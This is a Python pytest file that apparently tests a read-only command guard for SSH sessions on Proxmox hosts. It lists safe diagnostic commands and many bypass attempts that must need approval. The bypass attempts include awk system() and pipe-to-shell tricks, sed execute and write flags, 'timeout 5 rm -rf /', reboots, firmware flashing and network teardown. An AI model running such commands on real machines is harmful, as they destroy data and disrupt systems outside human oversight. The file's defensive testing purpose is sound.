        "bridge fdb show br vmbr0", "bridge vlan show", "cat /proc/cpuinfo", "ls /sys/class/net",
        "tail -n 5 /etc/pve/qemu-server/101.conf", "stat /etc/hosts", "du -sh /var/lib/vz", "df -h",
        "readlink -f /sys/class/net/eth0", "realpath /etc", "wc -l /etc/passwd", "sort -u /etc/group",
        "sort -k2 -t: f", "uniq -c f", "cut -d: -f1 /etc/passwd", "jq '.data[] | .name' f.json",
        "awk '{print $1}' /etc/hosts", "awk -F: '$3 >= 1000 {print $1}' /etc/passwd",
        "awk '/vmbr|eth/ {n++} END {print n}' f", "awk -v x=1 'NR==x' f", "awk '{ if ($2 > 5) print $1 }' f",
        "sed -n '1,5p' /etc/hosts", "sed -n -e '/^#/d' -e p f", "sed 's/a/b/g' f", "sed -ne 's/x/y/p' f",
        "sed -E 's|/a|/b|2;/^$/d' f", "sed '/x/{p;q}' f", "sed '$!N;s/\\n/ /' f", "sed 'y/abc/xyz/' f",
        "timeout 5 qm guest cmd 101 info", "timeout 10s lsof -nP", "timeout -k 2 5 sh -c 'dmesg -T | tail -n 20'",
        "lspci -vvv | grep -i -A5 vga", "ps aux | sort -k3 -nr | head",
    ],
)
def test_read_only_diagnostics_pass(command):
    assert ssh_review.readonly_reason(command, None, True, RULES) == "", command


@pytest.mark.parametrize(
    "command",
    [
        # awk: commands, redirects, pipes, includes
        "awk 'BEGIN{system(\"reboot\")}'", "awk '{system($0)}' f", "awk '{print > \"/etc/x\"}' f",
        "awk '{print >> \"/etc/x\"}' f", "awk '{print $1 > $2}' f", "awk '{print | \"sh\"}' f",
        "awk '{printf \"%s\", $0 | \"sh\"}' f", "awk 'BEGIN{\"id\" | getline x; print x}'",
        "awk 'BEGIN{while ((\"reboot\" | getline l) > 0) n++}'", "awk -f prog.awk f", "awk -e '{print}' f",
        "awk '@load \"filefuncs\"; {print}' f", "awk 'BEGIN{print |& \"/inet/tcp/0/h/80\"}'",
        "awk -o/tmp/x '{print}' f", "gawk '{print}' f", "awk", "awk '{print; x = $1 > \"f\"}'",
        # sed: in place, write, execute, script files
        "sed -i s/a/b/ f", "sed -ni p f", "sed --in-place s/a/b/ f", "sed -i.bak 1d f", "sed -f s.sed f",
        "sed 'w /etc/x' f", "sed -n '1w /etc/x' f", "sed 's/a/b/w /etc/x' f", "sed 's/a/b/gw /etc/x' f",
        "sed 's/.*/reboot/e' f", "sed 'e reboot' f", "sed '1e id' f", "sed 'W /tmp/x' f", "sed '/x/{w /y' f",
        "sed -e p -e 'w x' f", "sed --expression='s/a/b/e' f", "sed -s -i p f", "sed", "sed 's/a/b' f",
        # dmesg
        "dmesg -C", "dmesg -c", "dmesg --clear", "dmesg --read-clear", "dmesg -D", "dmesg -E", "dmesg -n 1",
        "dmesg --console-level 1", "dmesg --console-off", "dmesg --cons", "dmesg -TC", "dmesg -w", "dmesg --follow",
        # ip / bridge
        "ip link set eth0 down", "ip -s link set eth0 down", "ip addr add 1.2.3.4/24 dev eth0", "ip -j addr flush dev eth0",
        "ip route get 1.1.1.1 ; ip route flush all", "ip -d link del br0", "ip -s link -batch f", "ip monitor",
        "ip netns exec x reboot", "ip rule add from all", "bridge fdb add 00:11:22:33:44:55 dev eth0",
        "bridge link set dev eth0 state 0", "bridge vlan show -batch f",
        # qm guest cmd / agent
        "qm guest cmd 101 fsfreeze-freeze", "qm guest cmd 101 fsfreeze-thaw", "qm guest cmd 101 fsfreeze-status",
        "qm guest cmd 101 shutdown", "qm guest cmd 101 suspend-ram", "qm guest cmd 101 fstrim",
        "qm guest cmd 101 get-osinfo extra", "qm agent 101 shutdown", "qm guest cmd abc info",
        # pvesh / pvesm / pvecm / ha-manager
        "pvesh set /nodes/pve/qemu/101/config --memory 1", "pvesh create /nodes/pve/qemu/101/status/start",
        "pvesh delete /nodes/pve/qemu/101", "pvesh get /x && pvesh set /x", "pvesh ls /", "pvesh usage /",
        "pvesm free local:iso/x.iso", "pvesm alloc local 101 x 1G", "pvecm expected 1", "ha-manager set vm:101",
        "ha-manager migrate vm:101 pve2",
        # smartctl / ethtool / sensors
        "smartctl -t long /dev/sda", "smartctl -a -t short /dev/sda", "smartctl -s off /dev/sda",
        "smartctl -X /dev/sda", "smartctl -a --test=long /dev/sda", "smartctl -a --smart=off /dev/sda",
        "smartctl -a -o on /dev/sda", "smartctl -a -S on /dev/sda", "smartctl --set=standby,now /dev/sda",
        "smartctl -a --t=long /dev/sda", "smartctl /dev/sda", "ethtool -s eth0 speed 100", "ethtool -K eth0 tso off",
        "ethtool -A eth0 rx off", "ethtool -C eth0 rx-usecs 1", "ethtool -G eth0 rx 4096", "ethtool -L eth0 combined 1",
        "ethtool -E eth0 magic 1", "ethtool -f eth0 fw.bin", "ethtool -r eth0", "ethtool -p eth0 10",
        "ethtool -t eth0", "ethtool --set-eee eth0 eee off", "ethtool --change eth0 speed 10", "ethtool --features eth0 tso off",
        "ethtool -w eth0 data /tmp/x", "ethtool --reset eth0 all", "ethtool -U eth0 delete 1", "sensors -s",
        # timeout
        "timeout 5 reboot", "timeout 5 rm -rf /", "timeout 5s sed -i 1d f", "timeout 5 bash -c 'reboot'",
        "timeout -s KILL 5 ls", "timeout x ls", "timeout 5", "timeout 5 timeout 5 timeout 5 timeout 5 timeout 5 ls",
        # other side effects
        "mount -o remount,rw /", "mount /dev/sdb1 /mnt", "umount /mnt", "uniq in out", "uniq -c in /etc/out",
        "sort -o /etc/x f", "sort --output=/etc/x f", "sort --out=/etc/x f", "sort --compress-program=sh f",
        "tail --fol /var/log/x", "journalctl --vac=1M", "blkid -g", "blkid -c /etc/x", "lshw -dump /tmp/x.db",
        "findmnt --poll", "lsof -r 1", "lsof +r", "lsof -D b", "top", "top -b", "top -b -n1 -n 0", "lsmod x",
        "hostname newname", "setpci -s 00:00.0 0x4.w=0", "lspci > /tmp/x",
    ],
)
def test_diagnostic_bypass_attempts_need_approval(command):
    assert ssh_review.readonly_reason(command, None, True, RULES) != "", command
